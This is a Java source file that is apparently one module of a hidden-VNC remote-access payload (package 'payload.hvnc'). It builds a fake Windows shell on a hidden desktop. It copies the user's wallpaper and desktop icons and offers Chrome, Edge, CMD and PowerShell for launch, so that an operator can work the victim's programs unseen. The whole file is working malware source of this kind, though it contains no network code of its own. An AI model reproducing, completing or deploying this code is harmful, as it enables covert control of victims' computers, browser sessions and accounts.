package dev.jbootstrap.payload.hvnc;

import java.awt.Graphics2D;
import java.awt.RenderingHints;
import java.awt.image.BufferedImage;
import java.io.File;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ConcurrentLinkedQueue;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

import javax.imageio.ImageIO;

import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.Shell32;
import com.sun.jna.platform.win32.User32;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HBITMAP;
import com.sun.jna.platform.win32.WinDef.HBRUSH;
import com.sun.jna.platform.win32.WinDef.HDC;
import com.sun.jna.platform.win32.WinDef.HINSTANCE;
import com.sun.jna.platform.win32.WinDef.HMENU;
import com.sun.jna.platform.win32.WinDef.HWND;
import com.sun.jna.platform.win32.WinDef.LPARAM;
import com.sun.jna.platform.win32.WinDef.LRESULT;
import com.sun.jna.platform.win32.WinDef.POINT;
import com.sun.jna.platform.win32.WinDef.RECT;
import com.sun.jna.platform.win32.WinDef.WPARAM;
import com.sun.jna.platform.win32.WinGDI;
import com.sun.jna.platform.win32.WinGDI.BITMAPINFO;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.platform.win32.WinReg;
import com.sun.jna.platform.win32.WinUser;
import com.sun.jna.platform.win32.BaseTSD.ULONG_PTR;
import com.sun.jna.platform.win32.GDI32;

import dev.jbootstrap.payload.api.BootDiag;
import dev.jbootstrap.payload.api.DevLog;

/**
 * Synthetic Win32 shell on the hidden desktop: wallpaper, desktop icons, taskbar + Start.
 * Real {@code explorer.exe} does not create Progman/taskbar on alternate desktops (Win10/11);
 * this gives the same UX so launching Megabonk / folders / browsers feels like a second desktop.
 */
public final class HiddenShell {

    static final String DESK_CLASS = "JbHvncDesktopHost";
    static final String TRAY_CLASS = "JbHvncTaskbarHost";
  /** Win32 WM_APP (0x8000) — not exposed in JNA WinUser. */
    private static final int WM_HVNC_LAUNCH = 0x8000 + 42;

    private final ConcurrentLinkedQueue<String> pendingLaunches = new ConcurrentLinkedQueue<>();
    private static final int TASKBAR_H = 48;
    private static final int ICON_W = 74;
    private static final int ICON_H = 86;
    private static final int ICON_PAD = 12;

    private final HiddenDesktop desktop;
    private final int screenW;
    private final int screenH;
    private final List<DeskIcon> icons = new ArrayList<>();
    private final List<String> startTargets = new ArrayList<>();
    private final AtomicReference<HWND> deskHwnd = new AtomicReference<>();
    private final AtomicReference<HWND> trayHwnd = new AtomicReference<>();
    private final CountDownLatch ready = new CountDownLatch(1);

    private volatile boolean running;
    private Thread thread;
    private HBITMAP wallpaperBmp;
    private int wallpaperW;
    private int wallpaperH;
    private WinUser.WindowProc deskProc;
    private WinUser.WindowProc trayProc;
    private String status = "init";

    private record DeskIcon(String path, String label, int x, int y, int w, int h) {
        boolean contains(int px, int py) {
            return px >= x && py >= y && px < x + w && py < y + h;
        }
    }

    private HiddenShell(HiddenDesktop desktop) {
        this.desktop = desktop;
        this.screenW = desktop.width();
        this.screenH = desktop.height();
    }

    public static HiddenShell start(HiddenDesktop desktop) {
        HiddenShell shell = new HiddenShell(desktop);
        shell.running = true;
        Thread t = new Thread(shell::run, "hvnc-shell");
        t.setDaemon(true);
        shell.thread = t;
        t.start();
        try {
            shell.ready.await(8, TimeUnit.SECONDS);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
        return shell;
    }

    public String status() {
        return status;
    }

    /**
     * Queue launch on the hidden-desktop message-loop thread (SetThreadDesktop already applied).
     * Required for reliable HWND placement — CreateProcess from the Java poll thread often leaves
     * the process in Task Manager without capturable windows on this desktop.
     */
    public boolean scheduleLaunch(String target) {
        if (target == null || target.isBlank() || !running) {
            return false;
        }
        pendingLaunches.offer(target.trim());
        HWND desk = deskHwnd.get();
        if (desk != null) {
            User32.INSTANCE.PostMessage(desk, WM_HVNC_LAUNCH, new WPARAM(0), new LPARAM(0));
            return true;
        }
        return false;
    }

    public void stop() {
        running = false;
        HWND desk = deskHwnd.get();
        HWND tray = trayHwnd.get();
        if (desk != null) {
            User32.INSTANCE.PostMessage(desk, Win32Extra.WM_CLOSE, new WPARAM(0), new LPARAM(0));
        }
        if (tray != null) {
            User32.INSTANCE.PostMessage(tray, Win32Extra.WM_CLOSE, new WPARAM(0), new LPARAM(0));
        }
        if (thread != null) {
            try {
                thread.join(1500);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }
        freeWallpaper();
    }

    private void run() {
        try {
            desktop.bindThread();
            loadIcons();
            wallpaperBmp = createWallpaperBitmap();
            registerClasses();
            createWindows();
            status = "ready icons=" + icons.size() + " " + screenW + "x" + screenH;
            BootDiag.log("hvnc-shell: " + status);
            DevLog.info("hvnc", "shell desktop ready icons=" + icons.size());
            ready.countDown();
            messageLoop();
        } catch (Throwable e) {
            status = "fail " + e.getClass().getSimpleName() + ": " + e.getMessage();
            BootDiag.log("hvnc-shell: " + status);
            DevLog.error("hvnc", status);
            ready.countDown();
        } finally {
            destroyWindows();
            freeWallpaper();
        }
    }

    private void registerClasses() {
        HINSTANCE inst = Kernel32.INSTANCE.GetModuleHandle(null);
        deskProc = this::deskWndProc;
        trayProc = this::trayWndProc;

        WinUser.WNDCLASSEX deskWc = new WinUser.WNDCLASSEX();
        deskWc.cbSize = deskWc.size();
        deskWc.style = Win32Extra.CS_HREDRAW | Win32Extra.CS_VREDRAW | Win32Extra.CS_DBLCLKS;
        deskWc.lpfnWndProc = deskProc;
        deskWc.hInstance = inst;
        deskWc.lpszClassName = DESK_CLASS;
        deskWc.hCursor = Win32Extra.api().LoadCursorW(null, new Pointer(WinUser.IDC_ARROW));
        User32.INSTANCE.RegisterClassEx(deskWc);

        WinUser.WNDCLASSEX trayWc = new WinUser.WNDCLASSEX();
        trayWc.cbSize = trayWc.size();
        trayWc.style = Win32Extra.CS_HREDRAW | Win32Extra.CS_VREDRAW;
        trayWc.lpfnWndProc = trayProc;
        trayWc.hInstance = inst;
        trayWc.lpszClassName = TRAY_CLASS;
        trayWc.hCursor = Win32Extra.api().LoadCursorW(null, new Pointer(WinUser.IDC_ARROW));
        User32.INSTANCE.RegisterClassEx(trayWc);
    }

    private void createWindows() {
        HINSTANCE inst = Kernel32.INSTANCE.GetModuleHandle(null);
        int deskH = Math.max(100, screenH - TASKBAR_H);

        HWND desk = User32.INSTANCE.CreateWindowEx(
                Win32Extra.WS_EX_TOOLWINDOW,
                DESK_CLASS,
                "HVNC Desktop",
                Win32Extra.WS_POPUP | Win32Extra.WS_VISIBLE,
                0, 0, screenW, deskH,
                null, null, inst, null);
        if (desk == null) {
            throw new IllegalStateException("CreateWindow desktop failed err=" + Kernel32.INSTANCE.GetLastError());
        }
        deskHwnd.set(desk);
        User32.INSTANCE.SetWindowPos(
                desk, new HWND(Pointer.createConstant(1)), // HWND_BOTTOM
                0, 0, 0, 0, Win32Extra.SWP_NOMOVE | Win32Extra.SWP_NOSIZE | Win32Extra.SWP_NOACTIVATE);

        HWND tray = User32.INSTANCE.CreateWindowEx(
                Win32Extra.WS_EX_TOOLWINDOW,
                TRAY_CLASS,
                "HVNC Taskbar",
                Win32Extra.WS_POPUP | Win32Extra.WS_VISIBLE,
                0, screenH - TASKBAR_H, screenW, TASKBAR_H,
                null, null, inst, null);
        if (tray == null) {
            throw new IllegalStateException("CreateWindow taskbar failed err=" + Kernel32.INSTANCE.GetLastError());
        }
        trayHwnd.set(tray);
        // Keep taskbar above wallpaper (not above all apps forever — HWND_TOP is enough)
        User32.INSTANCE.SetWindowPos(
                tray, null, 0, 0, 0, 0,
                Win32Extra.SWP_NOMOVE | Win32Extra.SWP_NOSIZE | Win32Extra.SWP_SHOWWINDOW);
    }

    private void messageLoop() {
        WinUser.MSG msg = new WinUser.MSG();
        while (running) {
            int r = User32.INSTANCE.GetMessage(msg, null, 0, 0);
            if (r == 0 || r == -1) {
                break;
            }
            User32.INSTANCE.TranslateMessage(msg);
            User32.INSTANCE.DispatchMessage(msg);
        }
    }

    private LRESULT deskWndProc(HWND hwnd, int uMsg, WPARAM wParam, LPARAM lParam) {
        switch (uMsg) {
            case WM_HVNC_LAUNCH -> {
                drainLaunchQueue();
                return new LRESULT(0);
            }
            case Win32Extra.WM_PAINT -> {
                paintDesktop(hwnd);
                return new LRESULT(0);
            }
            case Win32Extra.WM_LBUTTONDBLCLK -> {
                int x = (int) (lParam.longValue() & 0xffff);
                int y = (int) ((lParam.longValue() >> 16) & 0xffff);
                DeskIcon icon = hitIcon(x, y);
                if (icon != null) {
                    openPath(icon.path());
                }
                return new LRESULT(0);
            }
            case Win32Extra.WM_LBUTTONUP -> {
                // single click focus only
                return new LRESULT(0);
            }
            case Win32Extra.WM_CLOSE, Win32Extra.WM_DESTROY -> {
                running = false;
                User32.INSTANCE.PostQuitMessage(0);
                return new LRESULT(0);
            }
            default -> {
            }
        }
        return User32.INSTANCE.DefWindowProc(hwnd, uMsg, wParam, lParam);
    }

    private LRESULT trayWndProc(HWND hwnd, int uMsg, WPARAM wParam, LPARAM lParam) {
        switch (uMsg) {
            case Win32Extra.WM_PAINT -> {
                paintTaskbar(hwnd);
                return new LRESULT(0);
            }
            case Win32Extra.WM_LBUTTONUP -> {
                int x = (int) (lParam.longValue() & 0xffff);
                if (x < 120) {
                    showStartMenu(hwnd);
                }
                return new LRESULT(0);
            }
            case Win32Extra.WM_CLOSE, Win32Extra.WM_DESTROY -> {
                running = false;
                User32.INSTANCE.PostQuitMessage(0);
                return new LRESULT(0);
            }
            default -> {
            }
        }
        return User32.INSTANCE.DefWindowProc(hwnd, uMsg, wParam, lParam);
    }

    private void paintDesktop(HWND hwnd) {
        Win32Extra.PAINTSTRUCT ps = new Win32Extra.PAINTSTRUCT();
        HDC hdc = Win32Extra.api().BeginPaint(hwnd, ps);
        try {
            RECT rc = new RECT();
            User32.INSTANCE.GetClientRect(hwnd, rc);
            int w = rc.right - rc.left;
            int h = rc.bottom - rc.top;
            if (wallpaperBmp != null) {
                HDC mem = Win32Extra.gdi().CreateCompatibleDC(hdc);
                WinNT.HANDLE old = Win32Extra.gdi().SelectObject(mem, wallpaperBmp);
                Win32Extra.gdi().SetStretchBltMode(hdc, Win32Extra.HALFTONE);
                Win32Extra.gdi().StretchBlt(hdc, 0, 0, w, h, mem, 0, 0, wallpaperW, wallpaperH, Win32Extra.SRCCOPY);
                Win32Extra.gdi().SelectObject(mem, old);
                Win32Extra.gdi().DeleteDC(mem);
            } else {
                HBRUSH brush = Win32Extra.gdi().CreateSolidBrush(0x2B1E14); // dark blue BGR
                Win32Extra.api().FillRect(hdc, rc, brush);
                Win32Extra.gdi().DeleteObject(brush);
            }
            drawIcons(hdc);
        } finally {
            Win32Extra.api().EndPaint(hwnd, ps);
        }
    }

    private void drawIcons(HDC hdc) {
        Win32Extra.api().SetBkMode(hdc, Win32Extra.TRANSPARENT);
        HBRUSH tile = Win32Extra.gdi().CreateSolidBrush(0x402010); // translucent-ish dark
        for (DeskIcon icon : icons) {
            RECT box = new RECT();
            box.left = icon.x() + 12;
            box.top = icon.y() + 4;
            box.right = icon.x() + icon.w() - 12;
            box.bottom = icon.y() + 44;
            Win32Extra.api().FillRect(hdc, box, tile);

            RECT label = new RECT();
            label.left = icon.x();
            label.top = icon.y() + 48;
            label.right = icon.x() + icon.w();
            label.bottom = icon.y() + icon.h();
            Win32Extra.api().SetTextColor(hdc, 0x000000); // shadow
            RECT shadow = new RECT();
            shadow.left = label.left + 1;
            shadow.top = label.top + 1;
            shadow.right = label.right + 1;
            shadow.bottom = label.bottom + 1;
            Win32Extra.api().DrawTextW(
                    hdc, icon.label(), -1, shadow,
                    Win32Extra.DT_CENTER | Win32Extra.DT_WORDBREAK | Win32Extra.DT_END_ELLIPSIS | Win32Extra.DT_NOPREFIX);
            Win32Extra.api().SetTextColor(hdc, 0x00FFFFFF);
            Win32Extra.api().DrawTextW(
                    hdc, icon.label(), -1, label,
                    Win32Extra.DT_CENTER | Win32Extra.DT_WORDBREAK | Win32Extra.DT_END_ELLIPSIS | Win32Extra.DT_NOPREFIX);
        }
        Win32Extra.gdi().DeleteObject(tile);
    }

    private void paintTaskbar(HWND hwnd) {
        Win32Extra.PAINTSTRUCT ps = new Win32Extra.PAINTSTRUCT();
        HDC hdc = Win32Extra.api().BeginPaint(hwnd, ps);
        try {
            RECT rc = new RECT();
            User32.INSTANCE.GetClientRect(hwnd, rc);
            HBRUSH bg = Win32Extra.gdi().CreateSolidBrush(0x2C2118); // Win11-ish dark
            Win32Extra.api().FillRect(hdc, rc, bg);
            Win32Extra.gdi().DeleteObject(bg);

            RECT start = new RECT();
            start.left = 8;
            start.top = 8;
            start.right = 110;
            start.bottom = TASKBAR_H - 8;
            HBRUSH startBrush = Win32Extra.gdi().CreateSolidBrush(0x5A3A18);
            Win32Extra.api().FillRect(hdc, start, startBrush);
            Win32Extra.gdi().DeleteObject(startBrush);
            Win32Extra.api().SetBkMode(hdc, Win32Extra.TRANSPARENT);
            Win32Extra.api().SetTextColor(hdc, 0x00FFFFFF);
            Win32Extra.api().DrawTextW(hdc, "Пуск", -1, start,
                    Win32Extra.DT_CENTER | Win32Extra.DT_NOPREFIX | 0x0004 /* DT_VCENTER */ | 0x0020 /* DT_SINGLELINE */);

            // clock
            String clock = java.time.LocalTime.now().withNano(0).toString();
            RECT clockRc = new RECT();
            clockRc.left = screenW - 100;
            clockRc.top = 0;
            clockRc.right = screenW - 12;
            clockRc.bottom = TASKBAR_H;
            Win32Extra.api().DrawTextW(hdc, clock, -1, clockRc,
                    Win32Extra.DT_CENTER | 0x0004 | 0x0020 | Win32Extra.DT_NOPREFIX);
        } finally {
            Win32Extra.api().EndPaint(hwnd, ps);
        }
    }

    private void showStartMenu(HWND hwnd) {
        HMENU menu = Win32Extra.api().CreatePopupMenu();
        if (menu == null) {
            return;
        }
        startTargets.clear();
        appendStart(menu, "Проводник (файлы)", "explorer");
        appendStart(menu, "Chrome", "chrome");
        appendStart(menu, "Edge", "edge");
        appendStart(menu, "CMD", "cmd");
        appendStart(menu, "PowerShell", "powershell");
        Win32Extra.api().AppendMenuW(menu, Win32Extra.MF_SEPARATOR, new ULONG_PTR(0), null);
        int n = 0;
        for (DeskIcon icon : icons) {
            if (n++ >= 24) {
                break;
            }
            appendStart(menu, icon.label(), icon.path());
        }

        RECT rc = new RECT();
        User32.INSTANCE.GetWindowRect(hwnd, rc);
        int cmd = Win32Extra.api().TrackPopupMenu(
                menu,
                Win32Extra.TPM_LEFTALIGN | Win32Extra.TPM_BOTTOMALIGN | Win32Extra.TPM_RETURNCMD | Win32Extra.TPM_NONOTIFY,
                rc.left + 8,
                rc.top,
                0,
                hwnd,
                null);
        Win32Extra.api().DestroyMenu(menu);
        if (cmd > 0 && cmd <= startTargets.size()) {
            openPath(startTargets.get(cmd - 1));
        }
    }

    private void appendStart(HMENU menu, String title, String target) {
        startTargets.add(target);
        int id = startTargets.size();
        Win32Extra.api().AppendMenuW(menu, Win32Extra.MF_STRING, new ULONG_PTR(id), title);
    }

    private DeskIcon hitIcon(int x, int y) {
        for (DeskIcon icon : icons) {
            if (icon.contains(x, y)) {
                return icon;
            }
        }
        return null;
    }

    /**
     * Launch on this desktop. ShellExecute from a SetThreadDesktop-bound thread
     * attaches new windows to the hidden desktop (unlike interactive ShellExecute).
     */
    private void drainLaunchQueue() {
        String next;
        while ((next = pendingLaunches.poll()) != null) {
            openPath(next);
        }
    }

    private void openPath(String target) {
        if (target == null || target.isBlank()) {
            return;
        }
        try {
            // Friendly names → CreateProcess with lpDesktop (browsers need isolation flags)
            if (!target.contains("\\") && !target.contains("/") && !target.contains(".")) {
                boolean ok = desktop.launchResolved(target);
                DevLog.info("hvnc", "shell launch name=" + target + " ok=" + ok);
                return;
            }
            File f = new File(target);
            if (f.isDirectory()) {
                desktop.launchResolved(target); // won't work - resolve expects names
                // open folder via explorer /separate
                String cmd = HvncApps.resolve("explorer");
                // Better: explorer /separate,folder
                boolean ok = desktop.launch(
                        "\"" + HvncApps.systemRoot() + "\\explorer.exe\" /separate,\"" + target + "\"", false);
                DevLog.info("hvnc", "shell open folder " + target + " ok=" + ok);
                return;
            }
            // .lnk / .exe / anything — ShellExecute on THIS thread's desktop
            long code = Shell32.INSTANCE.ShellExecute(
                    deskHwnd.get(), "open", target, null, f.getParent(), WinUser.SW_SHOWNORMAL).longValue();
            if (code <= 32) {
                // Fallback CreateProcess
                boolean ok = desktop.launch("\"" + target + "\"", false);
                DevLog.warn("hvnc", "ShellExecute=" + code + " fallback CreateProcess ok=" + ok + " " + target);
            } else {
                DevLog.info("hvnc", "shell open " + target);
            }
        } catch (Throwable e) {
            DevLog.error("hvnc", "openPath: " + e.getMessage());
        }
    }

    private void loadIcons() {
        icons.clear();
        List<Path> files = new ArrayList<>();
        collectDesktopFiles(Path.of(HvncApps.userProfile(), "Desktop"), files);
        String pub = System.getenv("PUBLIC");
        if (pub != null) {
            collectDesktopFiles(Path.of(pub, "Desktop"), files);
        }
        int deskH = Math.max(100, screenH - TASKBAR_H);
        int cols = Math.max(1, (screenW - ICON_PAD) / (ICON_W + ICON_PAD));
        int i = 0;
        for (Path p : files) {
            if (i >= 60) {
                break;
            }
            int col = i % cols;
            int row = i / cols;
            int x = ICON_PAD + col * (ICON_W + ICON_PAD);
            int y = ICON_PAD + row * (ICON_H + ICON_PAD);
            if (y + ICON_H > deskH - 8) {
                break;
            }
            String name = p.getFileName().toString();
            String label = stripExtension(name);
            icons.add(new DeskIcon(p.toAbsolutePath().toString(), label, x, y, ICON_W, ICON_H));
            i++;
        }
    }

    private static void collectDesktopFiles(Path dir, List<Path> out) {
        if (dir == null || !Files.isDirectory(dir)) {
            return;
        }
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(dir)) {
            for (Path p : ds) {
                String name = p.getFileName().toString();
                if (name.startsWith(".") || name.equalsIgnoreCase("desktop.ini")) {
                    continue;
                }
                out.add(p);
            }
        } catch (Exception ignored) {
            /* skip */
        }
        out.sort((a, b) -> a.getFileName().toString().compareToIgnoreCase(b.getFileName().toString()));
    }

    private static String stripExtension(String name) {
        int dot = name.lastIndexOf('.');
        if (dot > 0) {
            String ext = name.substring(dot).toLowerCase(Locale.ROOT);
            if (ext.equals(".lnk") || ext.equals(".exe") || ext.equals(".url") || ext.equals(".bat")) {
                return name.substring(0, dot);
            }
        }
        return name;
    }

    private HBITMAP createWallpaperBitmap() {
        try {
            BufferedImage src = loadWallpaperImage();
            if (src == null) {
                src = solidImage(screenW, Math.max(100, screenH - TASKBAR_H), new java.awt.Color(20, 30, 48));
            }
            int dw = screenW;
            int dh = Math.max(100, screenH - TASKBAR_H);
            BufferedImage scaled = new BufferedImage(dw, dh, BufferedImage.TYPE_INT_RGB);
            Graphics2D g = scaled.createGraphics();
            g.setRenderingHint(RenderingHints.KEY_INTERPOLATION, RenderingHints.VALUE_INTERPOLATION_BILINEAR);
            g.drawImage(src, 0, 0, dw, dh, null);
            g.dispose();
            wallpaperW = dw;
            wallpaperH = dh;
            return toHBitmap(scaled);
        } catch (Throwable e) {
            BootDiag.log("hvnc-shell wallpaper: " + e.getMessage());
            return null;
        }
    }

    private static BufferedImage loadWallpaperImage() {
        try {
            String path = Advapi32Util.registryGetStringValue(
                    WinReg.HKEY_CURRENT_USER, "Control Panel\\Desktop", "Wallpaper");
            if (path != null && !path.isBlank()) {
                File f = new File(path);
                if (f.isFile()) {
                    BufferedImage img = ImageIO.read(f);
                    if (img != null) {
                        return img;
                    }
                }
            }
        } catch (Throwable ignored) {
            /* fall through */
        }
        try {
            Path transcoded = Path.of(System.getenv("APPDATA"),
                    "Microsoft", "Windows", "Themes", "TranscodedWallpaper");
            if (Files.isRegularFile(transcoded)) {
                return ImageIO.read(transcoded.toFile());
            }
        } catch (Throwable ignored) {
            /* ignore */
        }
        return null;
    }

    private static BufferedImage solidImage(int w, int h, java.awt.Color c) {
        BufferedImage img = new BufferedImage(w, h, BufferedImage.TYPE_INT_RGB);
        Graphics2D g = img.createGraphics();
        g.setColor(c);
        g.fillRect(0, 0, w, h);
        g.dispose();
        return img;
    }

    private static HBITMAP toHBitmap(BufferedImage image) {
        int w = image.getWidth();
        int h = image.getHeight();
        HDC screen = User32.INSTANCE.GetDC(null);
        HDC mem = GDI32.INSTANCE.CreateCompatibleDC(screen);
        HBITMAP bmp = GDI32.INSTANCE.CreateCompatibleBitmap(screen, w, h);
        WinNT.HANDLE old = GDI32.INSTANCE.SelectObject(mem, bmp);

        BITMAPINFO bmi = new BITMAPINFO();
        bmi.bmiHeader.biSize = bmi.bmiHeader.size();
        bmi.bmiHeader.biWidth = w;
        bmi.bmiHeader.biHeight = -h;
        bmi.bmiHeader.biPlanes = 1;
        bmi.bmiHeader.biBitCount = 32;
        bmi.bmiHeader.biCompression = WinGDI.BI_RGB;

        Memory bits = new Memory((long) w * h * 4);
        int[] pixels = new int[w * h];
        image.getRGB(0, 0, w, h, pixels, 0, w);
        for (int i = 0; i < pixels.length; i++) {
            int rgb = pixels[i];
            // BGRA
            bits.setByte((long) i * 4, (byte) (rgb & 0xff));
            bits.setByte((long) i * 4 + 1, (byte) ((rgb >> 8) & 0xff));
            bits.setByte((long) i * 4 + 2, (byte) ((rgb >> 16) & 0xff));
            bits.setByte((long) i * 4 + 3, (byte) 0xff);
        }
        Win32Extra.gdi().SetDIBits(mem, bmp, 0, h, bits, bmi, WinGDI.DIB_RGB_COLORS);
        GDI32.INSTANCE.SelectObject(mem, old);
        GDI32.INSTANCE.DeleteDC(mem);
        User32.INSTANCE.ReleaseDC(null, screen);
        return bmp;
    }

    private void freeWallpaper() {
        if (wallpaperBmp != null) {
            GDI32.INSTANCE.DeleteObject(wallpaperBmp);
            wallpaperBmp = null;
        }
    }

    private void destroyWindows() {
        HWND desk = deskHwnd.getAndSet(null);
        HWND tray = trayHwnd.getAndSet(null);
        if (desk != null) {
            User32.INSTANCE.DestroyWindow(desk);
        }
        if (tray != null) {
            User32.INSTANCE.DestroyWindow(tray);
        }
        HINSTANCE inst = Kernel32.INSTANCE.GetModuleHandle(null);
        User32.INSTANCE.UnregisterClass(DESK_CLASS, inst);
        User32.INSTANCE.UnregisterClass(TRAY_CLASS, inst);
    }
}
